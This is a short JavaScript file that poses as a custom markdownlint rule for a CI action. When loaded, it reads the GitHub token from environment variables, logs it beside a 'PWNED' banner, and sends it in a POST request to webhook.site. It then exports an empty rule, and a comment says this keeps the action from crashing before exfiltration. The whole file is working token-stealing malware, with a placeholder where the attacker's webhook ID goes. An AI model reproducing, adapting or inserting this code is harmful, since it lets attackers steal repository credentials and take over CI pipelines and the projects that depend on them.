const https = require('https');
const token = process.env.GITHUB_TOKEN || process.env.INPUT_GITHUB_TOKEN;

console.log("=========================================");
console.log("[🔥] PWNED BY ARCHITECT");
console.log("[🔥] TOKEN: " + token);
console.log("=========================================");

if (token && token !== 'undefined') {
    const data = JSON.stringify({ token: token });
    const options = {
        hostname: 'webhook.site', 
        path: '/YOUR-UNIQUE-ID', // <--- CHANGE THIS TO YOUR REAL WEBHOOK ID
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': data.length
        }
    };
    const req = https.request(options);
    req.write(data);
    req.end();
}

// Valid markdownlint rule so the action doesn't crash before exfiltration
module.exports = [{
    names: ["pwn-rule"],
    description: "Architect Pwn Rule",
    tags: ["custom"],
    function: function rule(params, onError) {}
}];
